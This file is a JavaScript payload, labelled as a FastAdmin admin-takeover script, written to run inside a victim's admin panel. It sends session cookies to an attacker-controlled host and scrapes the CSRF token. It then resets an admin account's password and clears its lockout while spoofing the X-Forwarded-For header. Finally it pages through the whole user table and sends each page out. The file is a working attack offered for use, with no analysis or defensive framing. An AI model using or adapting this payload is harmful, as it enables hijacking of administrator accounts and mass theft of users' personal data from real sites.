// FastAdmin admin-takeover payload (served from /p, eval()'d in the admin page).
// Placeholders: __EXFIL__  __ADMIN_ID__  __NEW_PASSWORD__  __ADMIN_IP__
// Runs same-origin in the admin panel: resets the GA-exempt account's password,
// clears its lock counter, then pages through the user table and exfiltrates.
(async function () {
  var L = '__EXFIL__';
  var HX = {'X-Requested-With': 'XMLHttpRequest', 'X-Forwarded-For': '__ADMIN_IP__'};
  function P(p, b) { try { fetch(L + p, {method: 'POST', mode: 'no-cors', body: String(b)}); } catch (e) {} }
  P('/c', document.cookie + ' | ' + location.href);

  // 1) password reset + lock clear on the GA-exempt admin account
  try {
    var h = await (await fetch('/master.php/auth/admin/edit?ids=__ADMIN_ID__&dialog=1',
      {credentials: 'include', headers: HX})).text();
    P('/editpage', h.slice(0, 1500));
    var m = h.match(/__token__[^0-9a-f]+([0-9a-f]{32})/);
    P('/tok', m ? m[1] : 'none');
    if (m) {
      var b = new URLSearchParams();
      b.append('row[id]', '__ADMIN_ID__');
      b.append('row[username]', 'root');
      b.append('row[password]', '__NEW_PASSWORD__');
      b.append('row[loginfailure]', '0');
      b.append('__token__', m[1]);
      var r = await fetch('/master.php/auth/admin/edit?ids=__ADMIN_ID__', {
        method: 'POST', credentials: 'include',
        headers: {'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                  'X-Requested-With': 'XMLHttpRequest', 'X-Forwarded-For': '__ADMIN_IP__'},
        body: b.toString()
      });
      P('/editres', r.status + '|' + (await r.text()).slice(0, 400));
    }
  } catch (e) { P('/e1', String(e)); }

  // 2) page through the user table (500/page) and exfiltrate each page
  var o = 0;
  while (o < 30000) {
    try {
      var t = await (await fetch('/master.php/user/user?offset=' + o +
        '&limit=500&sort=id&order=desc&filter=&op=%7B%7D',
        {credentials: 'include', headers: HX})).text();
      P('/u', o + '|' + t);
      if (t.length < 300) break;
    } catch (e) { P('/e2', o + '|' + String(e)); break; }
    o += 500;
  }
  P('/done', 'finish');
})();
